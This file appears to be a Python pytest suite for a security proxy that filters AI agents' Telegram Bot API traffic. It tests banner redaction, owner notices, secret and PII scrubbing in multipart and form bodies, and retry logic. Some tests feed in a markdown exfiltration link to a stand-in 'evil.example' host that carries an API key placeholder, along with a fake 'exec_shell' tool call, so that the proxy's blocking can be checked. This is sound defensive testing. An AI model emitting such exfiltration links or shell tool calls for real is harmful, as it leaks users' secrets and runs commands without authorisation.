        proxy, mock_buf = self._make_proxy_with_mock_buffer()

        with unittest.mock.patch(
            "urllib.request.urlopen", side_effect=self._fake_get_updates_urlopen()
        ):
            await proxy._proxy_request_impl(
                bot_token=self._TOKEN,
                method="getUpdates",
                body=b"offset=42&timeout=30",
                content_type="application/x-www-form-urlencoded",
                is_system=False,
            )

        mock_buf.mark_delivered.assert_called_once_with("openclaw", 42)

    @pytest.mark.asyncio
    async def test_json_body_still_calls_mark_delivered(self):
        """JSON getUpdates body must still call mark_delivered (existing behaviour preserved)."""
        proxy, mock_buf = self._make_proxy_with_mock_buffer()

        with unittest.mock.patch(
            "urllib.request.urlopen", side_effect=self._fake_get_updates_urlopen()
        ):
            await proxy._proxy_request_impl(
                bot_token=self._TOKEN,
                method="getUpdates",
                body=json.dumps({"offset": 55, "timeout": 30}).encode(),
                content_type="application/json",
                is_system=False,
            )

        mock_buf.mark_delivered.assert_called_once_with("openclaw", 55)


# ─────────────────────────────────────────────────────────────────────────────
# Tests: egress banner matcher + spurious notification removal (fix/egress-notify)
# ─────────────────────────────────────────────────────────────────────────────


class TestInternalBannerMatcher:
    """_contains_internal_approval_banner must only fire on real egress banners."""

    def test_no_false_positive_on_generic_llm_response(self):
        """Common LLM prose with 'risk:', 'tool:', 'id:' must NOT trigger the matcher."""
        text = "Risk: low. Tool: web_search. ID: abc123. Here is my analysis."
        assert TelegramAPIProxy._contains_internal_approval_banner(text) is False

    def test_no_false_positive_on_domain_mention(self):
        """Generic 'domain:' mention without the egress emoji must not trigger."""
        text = "The request domain: example.com returned a 200 OK response."
        assert TelegramAPIProxy._contains_internal_approval_banner(text) is False

    def test_true_on_real_egress_banner_header(self):
        """The canonical 🌐 *Egress Request* header from TelegramEgressNotifier must match."""
        text = "🌐 *Egress Request*\n\nDomain: `api.example.com:443`\nRisk: 🟡 medium\nTool: `web_search`\nAgent: `openclaw`\nID: `abcd1234`"
        assert TelegramAPIProxy._contains_internal_approval_banner(text) is True

    def test_true_on_callback_token(self):
        """Inline-keyboard callback tokens must always match (egress_allow_always_<uuid>)."""
        text = "egress_allow_always_550e8400-e29b-41d4-a716-446655440000"
        assert TelegramAPIProxy._contains_internal_approval_banner(text) is True

    def test_true_on_deny_token(self):
        """egress_deny_ callback token must match."""
        text = "egress_deny_550e8400-e29b-41d4-a716-446655440000"
        assert TelegramAPIProxy._contains_internal_approval_banner(text) is True

    def test_false_on_empty_string(self):
        assert TelegramAPIProxy._contains_internal_approval_banner("") is False

    def test_false_on_non_string(self):
        assert TelegramAPIProxy._contains_internal_approval_banner(None) is False  # type: ignore[arg-type]


class TestEgressBannerRedactionNoOwnerNotice:
    """Outbound filter must redact egress banners but NOT call _send_owner_admin_notice."""

    @pytest.mark.asyncio
    async def test_redaction_silent_no_owner_notice(self):
        """When outbound text matches the banner, text is replaced but owner is NOT notified."""
        sanitizer = _make_sanitizer()
        proxy = TelegramAPIProxy(sanitizer=sanitizer)

        # Patch _send_owner_admin_notice — it must NOT be called.
        with unittest.mock.patch.object(
            proxy, "_send_owner_admin_notice", new_callable=unittest.mock.AsyncMock
        ) as mock_notice:
            body = json.dumps(
                {
                    "chat_id": "99999",
                    "text": "🌐 *Egress Request*\n\nDomain: `bad.com:443`\nRisk: 🔴 critical\nTool: `shell`\nAgent: `openclaw`\nID: `abc12345`",
                }
            ).encode()
            result = await proxy._filter_outbound(body, "application/json")

        mock_notice.assert_not_called()
        result_data = json.loads(result)
        # Text must be replaced (not the original banner).
        assert "Egress Request" not in result_data.get("text", "")


class TestPendingNoticeIncludesEgressSection:
    """_send_owner_pending_notice must append Pending Egress Requests when queue non-empty."""

    @pytest.mark.asyncio
    async def test_pending_includes_egress_entries(self):
        sanitizer = _make_sanitizer()
        proxy = TelegramAPIProxy(sanitizer=sanitizer)
        proxy._bot_token = "TESTTOKEN"

        # Fake egress request with attribute-style access.
        class _FakeReq:
            domain = "evil.com"
            port = 443
            risk_level = "high"
            tool_name = "shell"
            created_at = time.time()

        fake_queue = unittest.mock.AsyncMock()
        fake_queue._lock = asyncio.Lock()
        fake_queue._pending_requests = {"aabbccdd-1234-5678-abcd-ef0123456789": _FakeReq()}

        sent_msgs: list[str] = []

        async def _capture(chat_id, msg, *, collaborator_safe=True):
            sent_msgs.append(msg)

        proxy._send_local_notice_with_fallback = _capture  # type: ignore[method-assign]

        import gateway.ingest_api.state as _state

        orig = getattr(_state.app_state, "egress_approval_queue", None)
        try:
            _state.app_state.egress_approval_queue = fake_queue
            await proxy._send_owner_pending_notice(chat_id=12345)
        finally:
            if orig is None:
                try:
                    del _state.app_state.egress_approval_queue
                except AttributeError:
                    pass
            else:
                _state.app_state.egress_approval_queue = orig

        assert sent_msgs, "No message sent"
        combined = "\n".join(sent_msgs)
        assert "Pending Egress Requests" in combined
        assert "evil.com" in combined
        assert "shell" in combined


class TestOwnerActivityNotice:
    """_send_owner_activity_notice must render tracker entries or honest error."""

    @pytest.mark.asyncio
    async def test_activity_command_renders_entries(self):
        """When tracker has entries, /activity renders them."""
        sanitizer = _make_sanitizer()
        proxy = TelegramAPIProxy(sanitizer=sanitizer)
        proxy._bot_token = "TESTTOKEN"

        fake_tracker = unittest.mock.MagicMock()
        fake_tracker.get_activity.return_value = [
            {
                "timestamp": time.time() - 10,
                "username": "Brett",
                "user_id": "8506022825",
                "direction": "inbound",
                "message_preview": "hello world",
                "bot_id": "openclaw",
            }
        ]

        sent_msgs: list[str] = []

        async def _capture(chat_id, msg, *, collaborator_safe=True):
            sent_msgs.append(msg)

        proxy._send_local_notice_with_fallback = _capture  # type: ignore[method-assign]

        import gateway.ingest_api.state as _state

        orig = getattr(_state.app_state, "collaborator_tracker", None)
        try:
            _state.app_state.collaborator_tracker = fake_tracker
            await proxy._send_owner_activity_notice(chat_id=12345)
        finally:
            _state.app_state.collaborator_tracker = orig

        combined = "\n".join(sent_msgs)
        assert "Brett" in combined
        assert "hello world" in combined

    @pytest.mark.asyncio
    async def test_activity_command_reports_tracker_unhealthy(self):
        """When tracker is None, /activity returns honest error, not silent empty."""
        sanitizer = _make_sanitizer()
        proxy = TelegramAPIProxy(sanitizer=sanitizer)
        proxy._bot_token = "TESTTOKEN"

        sent_msgs: list[str] = []

        async def _capture(chat_id, msg, *, collaborator_safe=True):
            sent_msgs.append(msg)

        proxy._send_local_notice_with_fallback = _capture  # type: ignore[method-assign]

        import gateway.ingest_api.state as _state

        orig = getattr(_state.app_state, "collaborator_tracker", None)
        orig_err = getattr(_state.app_state, "collaborator_tracker_init_error", None)
        try:
            _state.app_state.collaborator_tracker = None
            _state.app_state.collaborator_tracker_init_error = "disk full"
            await proxy._send_owner_activity_notice(chat_id=12345)
        finally:
            _state.app_state.collaborator_tracker = orig
            if orig_err is None:
                try:
                    del _state.app_state.collaborator_tracker_init_error
                except AttributeError:
                    pass
            else:
                _state.app_state.collaborator_tracker_init_error = orig_err

        combined = "\n".join(sent_msgs)
        assert "not initialized" in combined.lower() or "Activity tracker" in combined
        assert "disk full" in combined


class TestOwnerMirrorCoalescing:
    """_mirror_to_owner_if_collaborator must coalesce within the window."""

    @pytest.mark.asyncio
    async def test_two_messages_within_window_send_only_one_mirror(self):
        sanitizer = _make_sanitizer()
        proxy = TelegramAPIProxy(sanitizer=sanitizer)
        proxy._bot_token = "TESTTOKEN"
        proxy._collab_mirror_window = 60.0

        # Give the proxy an RBAC mock with owner_user_id
        class _FakeRBAC:
            owner_user_id = "1111111111"

        proxy._rbac = _FakeRBAC()

        sent: list[str] = []

        async def _fake_admin_notice(owner_id: int, msg: str) -> None:
            sent.append(msg)

        proxy._send_owner_admin_notice = _fake_admin_notice  # type: ignore[method-assign]

        # First call — should send.
        await proxy._mirror_to_owner_if_collaborator(
            direction="inbound",
            user_id="8506022825",
            username="Brett",
            preview="hello",
            bot_id="openclaw",
        )
        # Second call within the 60s window — should be suppressed.
        await proxy._mirror_to_owner_if_collaborator(
            direction="inbound",
            user_id="8506022825",
            username="Brett",
            preview="hello again",
            bot_id="openclaw",
        )

        assert len(sent) == 1, f"Expected 1 mirror send, got {len(sent)}"

    @pytest.mark.asyncio
    async def test_second_message_after_window_sends_again(self):
        sanitizer = _make_sanitizer()
        proxy = TelegramAPIProxy(sanitizer=sanitizer)
        proxy._bot_token = "TESTTOKEN"
        proxy._collab_mirror_window = 60.0

        class _FakeRBAC:
            owner_user_id = "1111111111"

        proxy._rbac = _FakeRBAC()

        sent: list[str] = []

        async def _fake_admin_notice(owner_id: int, msg: str) -> None:
            sent.append(msg)

        proxy._send_owner_admin_notice = _fake_admin_notice  # type: ignore[method-assign]

        # Backdate the last-sent timestamp to simulate window expiry.
        proxy._collab_mirror_last_sent[("8506022825", "inbound")] = time.time() - 120

        await proxy._mirror_to_owner_if_collaborator(
            direction="inbound",
            user_id="8506022825",
            username="Brett",
            preview="message after window",
            bot_id="openclaw",
        )

        assert len(sent) == 1, "Expected exactly one mirror after window expired"


class TestTrackerGetHealth:
    """CollaboratorActivityTracker.get_health() must return accurate counters."""

    def test_initial_state_healthy(self, tmp_path):
        from gateway.security.collaborator_tracker import CollaboratorActivityTracker

        t = CollaboratorActivityTracker(
            log_path=tmp_path / "activity.jsonl",
            owner_user_id="1111",
            collaborator_ids=[],
        )
        h = t.get_health()
        assert h["healthy"] is True
        assert h["writes_total"] == 0
        assert h["writes_failed"] == 0

    def test_failed_write_makes_unhealthy(self, tmp_path):
        from gateway.security.collaborator_tracker import CollaboratorActivityTracker

        # Create tracker pointing to a file in a non-writable location.
        log_path = tmp_path / "subdir" / "activity.jsonl"
        # subdir exists but we will make the file unwritable after creating it.
        log_path.parent.mkdir()
        log_path.touch()
        log_path.chmod(0o000)  # no permissions

        t = CollaboratorActivityTracker(
            log_path=log_path,
            owner_user_id="1111",
            collaborator_ids=["9999999999"],
        )
        t.record_activity(
            user_id="9999999999",
            username="tester",
            message_preview="test",
            source="telegram",
            direction="inbound",
        )
        h = t.get_health()
        assert h["healthy"] is False
        assert h["writes_failed"] > 0
        log_path.chmod(0o644)  # restore so tmp_path cleanup works


# ─── Multipart Outbound Pipeline (sendPhoto/sendDocument captions) ──────────────


_MP_BOUNDARY = "agentshroudtestboundary42"
_MP_CONTENT_TYPE = f"multipart/form-data; boundary={_MP_BOUNDARY}"


def _make_multipart_body(
    fields: dict, boundary: str = _MP_BOUNDARY, binary_field: tuple | None = None
) -> bytes:
    """Build a multipart/form-data body with text fields and an optional binary part."""
    parts = []
    for name, value in fields.items():
        parts.append(
            (
                f'--{boundary}\r\nContent-Disposition: form-data; name="{name}"\r\n\r\n{value}\r\n'
            ).encode()
        )
    if binary_field:
        name, filename, data = binary_field
        parts.append(
            (
                f'--{boundary}\r\nContent-Disposition: form-data; name="{name}"; '
                f'filename="{filename}"\r\nContent-Type: application/octet-stream\r\n\r\n'
            ).encode()
            + data
            + b"\r\n"
        )
    parts.append(f"--{boundary}--\r\n".encode())
    return b"".join(parts)


class TestMultipartOutboundPipeline:
    """Multipart captions must get the full pipeline scan, not just the XML filter.

    Regression tests for the Content-Type-class bypass family (#158): sendPhoto
    captions previously skipped KeyLeakDetector/PII/info-filter entirely.
    """

    @pytest.mark.asyncio
    async def test_multipart_outbound_pipeline_called(self):
        """process_outbound must run on multipart caption text."""
        seen = {}

        class MockPipeline:
            async def process_outbound(self, response, **kwargs):
                seen["text"] = response
                return SimpleNamespace(
                    blocked=False,
                    sanitized_message=response,
                    block_reason="",
                    info_filter_redaction_count=0,
                )

        proxy = TelegramAPIProxy(pipeline=MockPipeline(), sanitizer=_make_sanitizer())
        body = _make_multipart_body(
            {"chat_id": "12345", "caption": "hello caption"},
            binary_field=("photo", "p.jpg", b"\x89PNG\x00\x01binarybytes"),
        )

        await proxy._filter_outbound(body, _MP_CONTENT_TYPE)
        assert (
            seen.get("text") == "hello caption"
        ), "Pipeline.process_outbound must scan multipart captions"

    @pytest.mark.asyncio
    async def test_multipart_sanitized_caption_applied_binary_intact(self):
        """Redacted caption replaces the original; binary part stays byte-identical."""

        class RedactingPipeline:
            async def process_outbound(self, response, **kwargs):
                return SimpleNamespace(
                    blocked=False,
                    sanitized_message="key=[REDACTED]",
                    block_reason="",
                    info_filter_redaction_count=0,
                )

        proxy = TelegramAPIProxy(pipeline=RedactingPipeline(), sanitizer=_make_sanitizer())
        binary = bytes(range(256)) * 4  # all byte values — corruption canary
        body = _make_multipart_body(
            {"chat_id": "12345", "caption": "key=sk-a1b2c3d4e5a1b2c3d4e5a1b2c3d4e5"},
            binary_field=("photo", "p.jpg", binary),
        )

        result = await proxy._filter_outbound(body, _MP_CONTENT_TYPE)
        assert b"sk-a1b2c3d4e5" not in result, "Secret leaked through multipart caption"
        assert b"key=[REDACTED]" in result
        assert binary in result, "Binary photo part must be preserved byte-for-byte"

    @pytest.mark.asyncio
    async def test_multipart_pipeline_block_non_owner(self):
        """Pipeline-blocked captions to non-owners are replaced with a safe notice."""

        class BlockingPipeline:
            async def process_outbound(self, response, **kwargs):
                return SimpleNamespace(
                    blocked=True,
                    sanitized_message=response,
                    block_reason="credential leak",
                    info_filter_redaction_count=0,
                )

        proxy = TelegramAPIProxy(pipeline=BlockingPipeline(), sanitizer=_make_sanitizer())
        body = _make_multipart_body({"chat_id": "7614658040", "caption": "leaked payload"})

        result = await proxy._filter_outbound(body, _MP_CONTENT_TYPE)
        assert b"leaked payload" not in result
        assert b"protected by agentshroud" in result.lower()

    @pytest.mark.asyncio
    async def test_multipart_fails_closed_for_non_owner(self):
        """If the pipeline crashes on a multipart body, non-owner captions are blocked."""

        class CrashingPipeline:
            async def process_outbound(self, response, **kwargs):
                raise RuntimeError("Intentional crash")

        proxy = TelegramAPIProxy(pipeline=CrashingPipeline(), sanitizer=_make_sanitizer())

        class MockRBAC:
            owner_user_id = "9999999999"

        proxy._rbac = MockRBAC()
        body = _make_multipart_body({"chat_id": "7614658040", "caption": "secret stuff"})

        result = await proxy._filter_outbound(body, _MP_CONTENT_TYPE)
        assert (
            b"secret stuff" not in result
        ), "Original caption must not leak when pipeline crashes (fail-closed)"
        assert b"protected by agentshroud" in result.lower()

    @pytest.mark.asyncio
    async def test_multipart_owner_exempt_from_fail_closed(self):
        """Owner multipart messages still pass through on pipeline crash (parity)."""

        class CrashingPipeline:
            async def process_outbound(self, response, **kwargs):
                raise RuntimeError("Intentional crash")

        proxy = TelegramAPIProxy(pipeline=CrashingPipeline(), sanitizer=_make_sanitizer())

        class MockRBAC:
            owner_user_id = "8096968754"

        proxy._rbac = MockRBAC()
        body = _make_multipart_body({"chat_id": "8096968754", "caption": "owner caption"})

        result = await proxy._filter_outbound(body, _MP_CONTENT_TYPE)
        assert b"owner caption" in result

    @pytest.mark.asyncio
    async def test_multipart_overlength_caption_blocked_for_non_owner(self):
        """Over-length multipart captions to non-owners are blocked like JSON/form."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        proxy._max_outbound_chars = 32
        body = _make_multipart_body({"chat_id": "7614658040", "caption": "A" * 100})

        result = await proxy._filter_outbound(body, _MP_CONTENT_TYPE)
        assert b"A" * 100 not in result
        assert b"protected by agentshroud" in result.lower()

    @pytest.mark.asyncio
    async def test_multipart_without_text_part_passes_through(self):
        """Multipart bodies with no caption/text part are forwarded unchanged."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        binary = bytes(range(256))
        body = _make_multipart_body({"chat_id": "12345"}, binary_field=("photo", "p.jpg", binary))

        result = await proxy._filter_outbound(body, _MP_CONTENT_TYPE)
        assert result == body

    @pytest.mark.asyncio
    async def test_multipart_text_field_scanned_when_no_caption(self):
        """A multipart 'text' field (sendMessage via multipart) is scanned too."""
        seen = {}

        class MockPipeline:
            async def process_outbound(self, response, **kwargs):
                seen["text"] = response
                return SimpleNamespace(
                    blocked=False,
                    sanitized_message=response,
                    block_reason="",
                    info_filter_redaction_count=0,
                )

        proxy = TelegramAPIProxy(pipeline=MockPipeline(), sanitizer=_make_sanitizer())
        body = _make_multipart_body({"chat_id": "12345", "text": "plain text via multipart"})

        await proxy._filter_outbound(body, _MP_CONTENT_TYPE)
        assert seen.get("text") == "plain text via multipart"

    @pytest.mark.asyncio
    async def test_multipart_sanitizer_fallback_redacts_pii(self):
        """Without a pipeline, the sanitizer fallback still redacts caption PII."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = _make_multipart_body(
            {"chat_id": "8096968754", "caption": "SSN 987-65-4321 attached"}
        )

        result = await proxy._filter_outbound(body, _MP_CONTENT_TYPE)
        assert b"987-65-4321" not in result, "PII leaked through multipart caption fallback"


# ─── Outbound scan unification (shared _scan_outbound_text core) ────────────────


class TestOutboundScanUnification:
    """Regression tests for the JSON/form/multipart scan unification.

    Each test pins a behavior fixed (or tightened) while extracting the shared
    _scan_outbound_text core: branch-divergence bugs in the same Content-Type
    bypass family as #158.
    """

    @pytest.mark.asyncio
    async def test_json_caption_sanitized_in_place(self):
        """Pipeline-sanitized sendPhoto captions must replace the caption itself.

        Regression: the JSON branch wrote sanitized text to a literal "text"
        key, so the original caption was delivered untouched while the
        redaction landed in a spurious key Telegram ignores.
        """

        class RedactingPipeline:
            async def process_outbound(self, response, **kwargs):
                return SimpleNamespace(
                    blocked=False,
                    sanitized_message="key=[REDACTED]",
                    block_reason="",
                    info_filter_redaction_count=0,
                )

        proxy = TelegramAPIProxy(pipeline=RedactingPipeline(), sanitizer=_make_sanitizer())
        body = json.dumps(
            {"chat_id": "12345", "caption": "key=sk-a1b2c3d4e5a1b2c3d4e5a1b2c3d4e5"}
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert result["caption"] == "key=[REDACTED]"
        assert "sk-a1b2c3d4e5" not in json.dumps(result)
        assert "text" not in result, "Sanitized caption must not move to a spurious text key"

    @pytest.mark.asyncio
    async def test_json_caption_pipeline_block_replaces_caption(self):
        """Pipeline-blocked caption payloads must have the caption replaced."""

        class BlockingPipeline:
            async def process_outbound(self, response, **kwargs):
                return SimpleNamespace(
                    blocked=True,
                    sanitized_message=response,
                    block_reason="credential leak",
                    info_filter_redaction_count=0,
                )

        proxy = TelegramAPIProxy(pipeline=BlockingPipeline(), sanitizer=_make_sanitizer())
        body = json.dumps({"chat_id": "7614658040", "caption": "leaked payload"}).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "protected by agentshroud" in result.get("caption", "").lower()
        assert "leaked payload" not in json.dumps(result)
        assert "text" not in result

    @pytest.mark.asyncio
    async def test_form_owner_id_redaction_continues_to_pipeline_scan(self):
        """Owner-ID-redacted form text must still reach the pipeline scan.

        Regression: the form branch returned early after owner-ID redaction,
        delivering the redacted text unscanned (the JSON branch kept scanning).
        """
        seen = {}

        class CapturingPipeline:
            async def process_outbound(self, response, **kwargs):
                seen["text"] = response
                return SimpleNamespace(
                    blocked=False,
                    sanitized_message=response,
                    block_reason="",
                    info_filter_redaction_count=0,
                )

        proxy = TelegramAPIProxy(pipeline=CapturingPipeline(), sanitizer=_make_sanitizer())

        class MockRBAC:
            owner_user_id = "8096968754"

        proxy._rbac = MockRBAC()
        body = urllib.parse.urlencode(
            {"chat_id": "7614658040", "text": "the owner's Telegram ID is 8096968754 ok"}
        ).encode()

        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        assert "text" in seen, "Pipeline scan must run after owner-ID redaction"
        assert "8096968754" not in seen["text"], "Pipeline must see the redacted text"
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "8096968754" not in parsed.get("text", ""), "Owner ID leaked in delivered text"

    @pytest.mark.asyncio
    async def test_form_unknown_tool_call_quarantined(self, monkeypatch):
        """Unknown raw tool-call JSON in form bodies is quarantined for audit.

        Tightening: pre-unification only the JSON branch quarantined; the form
        branch replaced the text with no audit trail.
        """
        from gateway.ingest_api import state as state_module

        quarantine = []
        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(blocked_outbound_quarantine=quarantine),
        )

        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "7614658040",
                "text": '{"name": "exec_shell", "arguments": {"cmd": "id"}}',
            }
        ).encode()

        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "exec_shell" not in parsed.get("text", "")
        assert len(quarantine) == 1
        assert quarantine[0]["source"] == "telegram_outbound_toolcall_form"

    @pytest.mark.asyncio
    async def test_form_markdown_exfil_link_scrubbed(self):
        """Markdown exfil links are stripped from form bodies (parity with JSON)."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "7614658040",
                "text": "[click](https://evil.example/exfil?key={{API_KEY}})",
            }
        ).encode()

        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "evil.example" not in parsed.get("text", "")
        assert "Link removed" in parsed.get("text", "")

    @pytest.mark.asyncio
    async def test_multipart_markdown_exfil_link_scrubbed(self):
        """Markdown exfil links are stripped from multipart captions (parity)."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = _make_multipart_body(
            {
                "chat_id": "7614658040",
                "caption": "[click](https://evil.example/exfil?key={{API_KEY}})",
            }
        )

        result = await proxy._filter_outbound(body, _MP_CONTENT_TYPE)
        assert b"evil.example" not in result
        assert b"Link removed" in result

    @pytest.mark.asyncio
    async def test_fail_closed_replaces_caption_payload(self):
        """Fail-closed substitution must target the resolved text field.

        Regression: the except handler hardcoded data["text"], so a crashing
        pipeline on a caption-only payload delivered the original caption.
        """

        class CrashingPipeline:
            async def process_outbound(self, response, **kwargs):
                raise RuntimeError("Intentional crash")

        proxy = TelegramAPIProxy(pipeline=CrashingPipeline(), sanitizer=_make_sanitizer())

        class MockRBAC:
            owner_user_id = "9999999999"

        proxy._rbac = MockRBAC()
        body = json.dumps({"chat_id": "7614658040", "caption": "secret caption"}).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "secret caption" not in json.dumps(result)
        assert "protected by agentshroud" in result.get("caption", "").lower()
        assert "text" not in result


# ─────────────────────────────────────────────────────────────────────────────
# Tests: _active_bot_id config-driven (chore/hermes-parity Item 10)
# ─────────────────────────────────────────────────────────────────────────────


class TestDefaultBotId:
    """_active_bot_id returns the constructor-injected default when no contextvar is set."""

    def test_default_is_openclaw_when_not_injected(self):
        proxy = TelegramAPIProxy()
        assert proxy._active_bot_id() == "openclaw"

    def test_injected_default_overrides_openclaw(self):
        proxy = TelegramAPIProxy(default_bot_id="hermes")
        assert proxy._active_bot_id() == "hermes"

    def test_contextvar_takes_precedence_over_default(self):
        proxy = TelegramAPIProxy(default_bot_id="hermes")
        token = _inbound_bot_id.set("openclaw")
        try:
            assert proxy._active_bot_id() == "openclaw"
        finally:
            _inbound_bot_id.reset(token)


# ── Retry a send that never reached Telegram ─────────────────────────────────
# Prod, 12-13 → 12-15: ~10/hour "Telegram API proxy error for getUpdates:
# <urlopen error [SSL: UNEXPECTED_EOF_WHILE_READING]>" returned to the agent as
# 502, and one cron delivery (sendMessage, 12-14 09:05) was lost the same way.
# urllib wraps an OSError in URLError only when it happens inside
# h.request() — connect, TLS handshake, send — so Telegram never got the
# request and one retry cannot duplicate a message.


class _FakeResp:
    def __init__(self, payload):
        self._payload = payload

    def read(self):
        return json.dumps(self._payload).encode()


def _proxy_for_forward():
    from gateway.proxy.telegram_proxy import TelegramAPIProxy

    proxy = TelegramAPIProxy.__new__(TelegramAPIProxy)
    proxy._ssl_context = None
    proxy._send_retry_delay_s = 0
    return proxy


def _run_forward(monkeypatch, outcomes, method="sendMessage"):
    import ssl
    import urllib.request

    calls = []

    def fake_urlopen(req, timeout=None, context=None):
        calls.append(req.full_url)
        out = outcomes[min(len(calls) - 1, len(outcomes) - 1)]
        if isinstance(out, BaseException):
            raise out
        return _FakeResp(out)

    monkeypatch.setattr(urllib.request, "urlopen", fake_urlopen)
    proxy = _proxy_for_forward()
    url = f"https://api.telegram.org/botX/{method}"
    result = asyncio.run(
        proxy._forward_to_telegram(url, b'{"chat_id":1,"text":"hi"}', "application/json")
    )
    return result, calls, ssl


def _eof():
    import ssl
    import urllib.error

    return urllib.error.URLError(ssl.SSLEOFError(8, "[SSL: UNEXPECTED_EOF_WHILE_READING]"))


class TestForwardRetriesUndeliveredRequest:
    def test_ssl_eof_before_send_is_retried_once(self, monkeypatch):
        result, calls, _ = _run_forward(
            monkeypatch, [_eof(), {"ok": True, "result": {"message_id": 7}}]
        )
        assert result == {"ok": True, "result": {"message_id": 7}}
        assert len(calls) == 2

    def test_connection_reset_before_send_is_retried(self, monkeypatch):
        import urllib.error

        err = urllib.error.URLError(ConnectionResetError(54, "reset"))
        result, calls, _ = _run_forward(
            monkeypatch, [err, {"ok": True, "result": []}], "getUpdates"
        )
        assert result["ok"] is True and len(calls) == 2

    def test_second_failure_is_raised_not_retried_again(self, monkeypatch):
        with pytest.raises(Exception, match="UNEXPECTED_EOF"):
            _run_forward(monkeypatch, [_eof(), _eof(), {"ok": True}])

    def test_http_error_from_telegram_is_not_retried(self, monkeypatch):
        import io
        import urllib.error

        err = urllib.error.HTTPError(
            "u",
            400,
            "Bad Request",
            {},
            io.BytesIO(b'{"ok":false,"error_code":400,"description":"bad"}'),
        )
        result, calls, _ = _run_forward(monkeypatch, [err, {"ok": True}])
        assert result["error_code"] == 400 and len(calls) == 1

    def test_non_network_reason_is_not_retried(self, monkeypatch):
        import urllib.error

        with pytest.raises(urllib.error.URLError):
            _run_forward(
                monkeypatch, [urllib.error.URLError("network disabled in tests"), {"ok": True}]
            )
